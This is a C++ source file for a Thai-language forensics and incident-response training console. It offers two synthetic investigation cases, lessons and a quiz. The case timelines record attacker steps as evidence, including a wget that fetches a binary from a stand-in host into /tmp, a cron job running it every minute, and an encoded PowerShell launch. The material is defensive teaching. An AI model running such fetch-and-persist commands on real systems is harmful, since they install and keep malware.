#include <iostream>
#include <string>
#include <vector>
#include <sstream>
#include <iomanip>
#include <algorithm>

const std::string RED    = "\033[0;31m";
const std::string GREEN  = "\033[0;32m";
const std::string YELLOW = "\033[1;33m";
const std::string CYAN   = "\033[0;36m";
const std::string BLUE   = "\033[0;34m";
const std::string MAGENTA= "\033[0;35m";
const std::string BOLD   = "\033[1m";
const std::string RESET  = "\033[0m";

struct Event {
    std::string time;
    std::string source;
    std::string detail;
    bool suspicious;
};

struct Case {
    std::string name;
    std::string title;
    std::string scenario;
    std::vector<Event> timeline;
    std::vector<std::string> memory;
    std::vector<std::string> network;
    std::vector<std::string> disk;
    std::vector<std::string> iocs;
    std::string root_cause;
    std::string recommendation;
};

const std::vector<Case> CASES = {
    {
        "case_01", "Phishing → Credential Theft",
        "ผู้ใช้แจ้งว่าได้อีเมลแนบไฟล์ แล้วเครื่องทำงานผิดปกติ ทีม IR เข้าเก็บหลักฐาน",
        {
            {"08:41:12", "Email/Proxy", "เปิด invoice.xlsm จากอีเมลภายนอก", true},
            {"08:41:20", "Sysmon(1)",  "excel.exe -> spawned powershell.exe -enc <base64>", true},
            {"08:41:23", "Sysmon(3)",  "powershell.exe เชื่อมต่อ 198.51.100.23:443", true},
            {"08:43:05", "Security(4688)", "rundll32.exe รันจาก %TEMP%", true},
            {"08:50:00", "Security(4624)", "logon ปกติของผู้ใช้ (baseline)", false},
            {"09:05:31", "Sysmon(11)", "เขียนไฟล์ %APPDATA%\\upd.exe", true},
            {"09:06:00", "Registry",  "Run key: HKCU\\...\\Run\\Updater = upd.exe", true},
        },
        {"powershell.exe (PID 4102) — encoded command, network active",
         "upd.exe (PID 4550) — unsigned, ทำงานจาก APPDATA",
         "injected thread ใน explorer.exe (PID 1288)",
         "network: การเชื่อมต่อค้างไป 198.51.100.23"},
        {"beacon ทุก ~120s ไป 198.51.100.23:443 (TEST-NET synthetic)",
         "DNS: cdn.example.invalid (fast-flux-like)",
         "TLS SNI ปลอมเลียน CDN",
         "ปริมาณ upload ผิดปกติช่วง 09:10"},
        {"invoice.xlsm (macro) ใน Downloads",
         "%APPDATA%\\upd.exe (dropper payload)",
         "Prefetch: POWERSHELL.EXE-*.pf ยืนยันการรัน",
         "$MFT timestamp ของ upd.exe ถูก timestomp"},
        {"ip: 198.51.100.23", "domain: cdn.example.invalid",
         "file: upd.exe", "regkey: HKCU\\...\\Run\\Updater"},
        "Macro ใน invoice.xlsm รัน PowerShell โหลด payload (upd.exe) ตั้ง persistence ผ่าน Run key และ beacon ไป C2",
        "รีเซ็ตรหัสผู้ใช้+ล้างเครื่อง, block IOC, ปิด macro จากอินเทอร์เน็ต, เพิ่ม log PowerShell ScriptBlock"
    },
    {
        "case_02", "Linux Web Server Compromise",
        "เว็บเซิร์ฟเวอร์ Linux มี process แปลก + traffic ขาออกสูง ตรวจสอบ post-incident",
        {
            {"02:14:03", "access.log", "POST /upload.php สำเร็จจาก 203.0.113.9", true},
            {"02:14:05", "filesystem", "สร้าง /var/www/html/uploads/s.php (webshell)", true},
            {"02:15:40", "auth.log",  "sudo ไม่สำเร็จหลายครั้งจาก www-data", true},
            {"02:20:11", "bash_history", "wget http://mirror.example.invalid/x -O /tmp/x", true},
            {"02:21:00", "cron",       "เพิ่ม cron: * * * * * /tmp/x", true},
            {"03:00:00", "syslog",     "logrotate ปกติ (baseline)", false},
            {"03:12:44", "netflow",    "เชื่อมต่อออก 45.77.0.0/16 พอร์ตสูง", true},
        },
        {"/tmp/x (PID 8890) — no backing file on disk (deleted)",
         "hidden process ผ่าน LD_PRELOAD",
         "network connection ค้างจาก /tmp/x"},
        {"outbound ไป mirror.example.invalid (payload)",
         "beacon ไป 45.77.x.x", "DNS tunneling น่าสงสัย"},
        {"/var/www/html/uploads/s.php (webshell)",
         "/tmp/x (dropped binary, deleted แต่ยังใน memory)",
         "cron entry ที่ /var/spool/cron",
         "แก้ไข ~/.bashrc เพื่อ persistence"},
        {"ip: 203.0.113.9 (attacker)", "domain: mirror.example.invalid",
         "file: s.php", "path: /tmp/x"},
        "อัปโหลด webshell ผ่าน upload.php ที่ไม่ validate → รัน command → โหลด binary → persistence ผ่าน cron",
        "ถอดเซิร์ฟเวอร์ออก, กู้จาก backup สะอาด, patch upload.php, จำกัดสิทธิ์ www-data, ตรวจ integrity"
    },
};

struct Lesson { std::string topic; std::string title; std::string body; };

const std::vector<Lesson> LESSONS = {
    {"phases", "IR Lifecycle (NIST / PICERL)",
     "Preparation   - เตรียมทีม เครื่องมือ playbook logging\n"
     "Identification- ตรวจจับและยืนยันว่าเกิด incident\n"
     "Containment   - จำกัดความเสียหาย (short/long term)\n"
     "Eradication   - กำจัดต้นเหตุ (malware, backdoor, account)\n"
     "Recovery      - กู้ระบบกลับสู่ปกติและเฝ้าระวัง\n"
     "Lessons       - สรุปบทเรียน ปรับปรุง detection/process"},
    {"order", "Order of Volatility",
     "เก็บหลักฐานจาก 'หายง่าย' ไป 'ทนที่สุด':\n"
     "  1) CPU registers / cache\n  2) RAM (memory dump)\n"
     "  3) network state / connections\n  4) running processes\n"
     "  5) disk\n  6) logs ระยะไกล / archive\n"
     "  หลักการ: อย่าปิดเครื่องก่อน dump RAM ถ้ายังทำได้"},
    {"disk", "Disk Forensics",
     "  - Image ก่อน (dd/E01) แล้ววิเคราะห์บนสำเนา ห้ามแตะต้นฉบับ\n"
     "  - Hash ต้นฉบับ+สำเนา (chain of custody)\n"
     "  - $MFT / timestamps (MACB) — ระวัง timestomping\n"
     "  - ไฟล์ที่ถูกลบ / slack space / carving\n"
     "  - Windows: Prefetch, Amcache, ShimCache, Registry hives, Event Logs\n"
     "  - Linux: /var/log, bash_history, cron, systemd units"},
    {"memory", "Memory Forensics",
     "  - เครื่องมือ: Volatility/Rekall\n"
     "  - pslist/psscan หา process ซ่อน\n"
     "  - netscan ดู connection ที่ไม่อยู่บน disk แล้ว\n"
     "  - malfind หา injected code\n"
     "  - dlllist / handles / cmdline ประกอบบริบท\n"
     "  - จับ fileless malware ที่อยู่แต่ใน RAM"},
    {"network", "Network Forensics",
     "  - pcap: Wireshark/tshark, Zeek สำหรับ log ระดับ flow\n"
     "  - หา C2 beaconing (ช่วงเวลาสม่ำเสมอ)\n"
     "  - DNS ผิดปกติ / DGA / tunneling\n"
     "  - ปริมาณ upload = อาจ exfiltration\n"
     "  - correlate IOC กับ host artifacts"},
    {"custody", "Chain of Custody",
     "  - บันทึก ใคร-อะไร-เมื่อไหร่-ที่ไหน ทุกครั้งที่แตะหลักฐาน\n"
     "  - hash ยืนยัน integrity ก่อน/หลัง\n"
     "  - เก็บต้นฉบับ read-only (write blocker)\n"
     "  - เอกสารต้องพร้อมใช้ในทางกฎหมาย"},
};

void print_banner() {
    std::cout << BLUE << BOLD << R"(
  ██████╗ ███████╗██╗██████╗     ██╗      █████╗ ██████╗
  ██╔══██╗██╔════╝██║██╔══██╗    ██║     ██╔══██╗██╔══██╗
  ██║  ██║█████╗  ██║██████╔╝    ██║     ███████║██████╔╝
  ██║  ██║██╔══╝  ██║██╔══██╗    ██║     ██╔══██║██╔══██╗
  ██████╔╝██║     ██║██║  ██║    ███████╗██║  ██║██████╔╝
  ╚═════╝ ╚═╝     ╚═╝╚═╝  ╚═╝    ╚══════╝╚═╝  ╚═╝╚═════╝
    SecArch DFIR Lab v1.0 — Forensics & Incident Response
)" << RESET;
    std::cout << YELLOW
              << "  [!] เคสและหลักฐานทั้งหมดเป็นข้อมูลสังเคราะห์ (synthetic) เพื่อการฝึกเท่านั้น\n"
              << RESET << "\n";
}

void print_help() {
    std::cout << "\n" << BOLD << "Commands:\n" << RESET
              << "  help                 แสดง help\n"
              << "  cases                แสดงเคสฝึกทั้งหมด\n"
              << "  investigate <name>   เข้าสืบสวนเคส (เช่น investigate case_01)\n"
              << "  phases               วงจร Incident Response\n"
              << "  learn <topic>        อ่านบทเรียน (phases/order/disk/memory/network/custody)\n"
              << "  lessons              แสดงหัวข้อบทเรียน\n"
              << "  quiz                 ทดสอบความรู้ DFIR\n"
              << "  exit / quit          ออก\n\n";
}

void show_cases() {
    std::cout << "\n" << BOLD << std::left << std::setw(12) << "Case" << "Title" << RESET << "\n";
    std::cout << CYAN << std::string(60, '-') << RESET << "\n";
    for (const auto& c : CASES)
        std::cout << "  " << GREEN << std::setw(10) << c.name << RESET << c.title << "\n";
    std::cout << "\n  ใช้: " << GREEN << "investigate <name>" << RESET << "\n\n";
}

const Case* find_case(const std::string& name) {
    for (const auto& c : CASES) if (c.name == name) return &c;
    return nullptr;
}

void show_timeline(const Case& c) {
    std::cout << "\n  " << BOLD << CYAN << "Super Timeline" << RESET << "\n";
    std::cout << CYAN << std::string(70, '-') << RESET << "\n";
    for (const auto& e : c.timeline) {
        std::string mark = e.suspicious ? RED + std::string("[!]") + RESET : GREEN + std::string("[ ]") + RESET;
        std::cout << "  " << mark << " " << BOLD << e.time << RESET
                  << "  " << std::left << std::setw(16) << e.source << e.detail << "\n";
    }
    std::cout << YELLOW << "\n  [i] [!] = เหตุการณ์น่าสงสัย ลองไล่ความสัมพันธ์เป็นลำดับเวลา\n\n" << RESET;
}

void show_list(const std::string& title, const std::vector<std::string>& v, const std::string& color) {
    std::cout << "\n  " << BOLD << color << title << RESET << "\n";
    for (const auto& x : v) std::cout << "    - " << x << "\n";
    std::cout << "\n";
}

void investigate(const std::string& name) {
    const Case* cp = find_case(name);
    if (!cp) { std::cout << RED << "  ไม่พบเคส: " << name << RESET << "\n\n"; return; }
    const Case& c = *cp;

    std::cout << "\n" << GREEN << "  [*] เปิดเคส: " << BOLD << c.name << RESET << " — " << c.title << "\n";
    std::cout << CYAN << std::string(64, '-') << RESET << "\n";
    std::cout << "  " << c.scenario << "\n\n";
    std::cout << BOLD << "  คำสั่ง: " << RESET
              << "timeline | memory | network | disk | iocs | report | back\n\n";

    std::string cmd;
    while (true) {
        std::cout << BLUE << "dfir" << RESET << "(" << YELLOW << c.name << RESET << ") > ";
        if (!std::getline(std::cin, cmd)) break;
        if (cmd.empty()) continue;
        if (cmd == "back" || cmd == "exit") break;

        if (cmd == "timeline") show_timeline(c);
        else if (cmd == "memory")  show_list("Memory artifacts (RAM)", c.memory, MAGENTA);
        else if (cmd == "network") show_list("Network artifacts", c.network, CYAN);
        else if (cmd == "disk")    show_list("Disk artifacts", c.disk, YELLOW);
        else if (cmd == "iocs")    show_list("Indicators of Compromise", c.iocs, RED);
        else if (cmd == "report") {
            std::cout << "\n  " << BOLD << CYAN << "IR Report — " << c.name << RESET << "\n";
            std::cout << CYAN << std::string(64, '-') << RESET << "\n";
            std::cout << "  " << BOLD << "Root cause : " << RESET << c.root_cause << "\n\n";
            std::cout << "  " << BOLD << GREEN << "Recommendation:\n" << RESET << "  " << c.recommendation << "\n\n";
        } else {
            std::cout << RED << "  ไม่รู้จัก: " << cmd << RESET
                      << " (timeline/memory/network/disk/iocs/report/back)\n";
        }
    }
}

void show_lessons() {
    std::cout << "\n" << BOLD << CYAN << "  บทเรียน:\n" << RESET;
    for (const auto& l : LESSONS)
        std::cout << "    " << GREEN << std::left << std::setw(10) << l.topic << RESET << l.title << "\n";
    std::cout << "\n  ใช้: " << GREEN << "learn <topic>" << RESET << "\n\n";
}

void learn(const std::string& topic) {
    for (const auto& l : LESSONS) {
        if (l.topic != topic) continue;
        std::cout << "\n" << BOLD << CYAN << "  " << l.title << RESET << "\n";
        std::cout << CYAN << std::string(60, '-') << RESET << "\n";
        std::istringstream ss(l.body); std::string line;
        while (std::getline(ss, line)) std::cout << "  " << line << "\n";
        std::cout << "\n";
        return;
    }
    std::cout << RED << "  ไม่พบบทเรียน: " << topic << RESET
              << " (phases/order/disk/memory/network/custody)\n\n";
}

void quiz() {
    struct Q { std::string q; std::vector<std::string> opt; int ans; std::string ex; };
    std::vector<Q> qs = {
        {"ตาม order of volatility ควรเก็บอะไรก่อน?",
         {"disk image", "RAM (memory)", "log archive", "backup tape"}, 1,
         "RAM หายเมื่อปิดเครื่อง ต้อง dump ก่อน disk เสมอ (ถ้าเครื่องยังเปิด)"},
        {"เจอ process ที่มี connection แต่ไม่มีไฟล์บน disk บ่งบอกอะไร?",
         {"ปกติ", "fileless / deleted binary — ดูใน memory", "printer driver", "ไฟล์ระบบ"}, 1,
         "fileless malware อยู่แต่ใน RAM — memory forensics (netscan/malfind) ช่วยได้"},
        {"timestomping คืออะไร?",
         {"ลบไฟล์", "ปลอมแปลง timestamp ของไฟล์", "เข้ารหัสไฟล์", "บีบอัดไฟล์"}, 1,
         "attacker แก้ MACB timestamp เพื่อกลบร่องรอย — เทียบกับ $MFT/USN journal จับได้"},
        {"หลักฐานสำคัญของการรันโปรแกรมบน Windows อยู่ที่ไหน?",
         {"Prefetch / Amcache / ShimCache", "Recycle Bin", "Desktop", "Fonts"}, 0,
         "Prefetch, Amcache, ShimCache บันทึกร่องรอยการ execute โปรแกรม"},
        {"ขั้นตอน Containment ใน IR หมายถึงอะไร?",
         {"หาต้นเหตุ", "จำกัดความเสียหายไม่ให้ลาม", "เขียนรายงาน", "กู้ระบบ"}, 1,
         "Containment = จำกัดขอบเขต (เช่น isolate host) ก่อน eradicate และ recover"},
    };
    std::cout << "\n" << BOLD << CYAN << "  DFIR Quiz" << RESET << "\n"
              << CYAN << std::string(50, '-') << RESET << "\n\n";
    int score = 0;
    for (size_t i = 0; i < qs.size(); i++) {
        std::cout << BOLD << "  Q" << (i+1) << ": " << qs[i].q << RESET << "\n\n";
        for (size_t j = 0; j < qs[i].opt.size(); j++)
            std::cout << "  " << (j+1) << ". " << qs[i].opt[j] << "\n";
        std::cout << "\n  คำตอบ (1-" << qs[i].opt.size() << "): ";
        std::string a; std::getline(std::cin, a);
        int ans = -1; try { ans = a.empty() ? -1 : std::stoi(a) - 1; } catch (...) { ans = -1; }
        if (ans == qs[i].ans) { std::cout << GREEN << "\n  ถูกต้อง! " << RESET << qs[i].ex << "\n\n"; score++; }
        else std::cout << RED << "\n  ผิด! " << RESET << "คำตอบคือ: " << YELLOW << qs[i].opt[qs[i].ans]
                       << RESET << "\n  " << qs[i].ex << "\n\n";
    }
    std::cout << BOLD << "  คะแนน: " << GREEN << score << "/" << qs.size() << RESET << "\n\n";
}

int main(int argc, char* argv[]) {
    if (argc > 1) {
        std::string a = argv[1];
        if (a == "--help" || a == "-h") { print_banner(); print_help(); return 0; }
    }
    print_banner();
    print_help();

    std::string cmd;
    while (true) {
        std::cout << BLUE << "dfir" << RESET << " > ";
        if (!std::getline(std::cin, cmd)) break;
        if (cmd.empty()) continue;
        if (cmd == "exit" || cmd == "quit" || cmd == "q") {
            std::cout << "\n" << CYAN << "  ปิดเคส — เก็บ chain of custody ให้ครบเสมอครับ\n\n" << RESET; break;
        }
        if (cmd == "help")    { print_help();   continue; }
        if (cmd == "cases")   { show_cases();   continue; }
        if (cmd == "phases")  { learn("phases");continue; }
        if (cmd == "lessons") { show_lessons(); continue; }
        if (cmd == "quiz")    { quiz();         continue; }
        if (cmd.rfind("investigate ", 0) == 0 && cmd.size() > 12) { investigate(cmd.substr(12)); continue; }
        if (cmd.rfind("learn ", 0) == 0 && cmd.size() > 6)        { learn(cmd.substr(6));        continue; }
        std::cout << RED << "  ไม่รู้จัก command: " << cmd << RESET << " (พิมพ์ help)\n\n";
    }
    return 0;
}
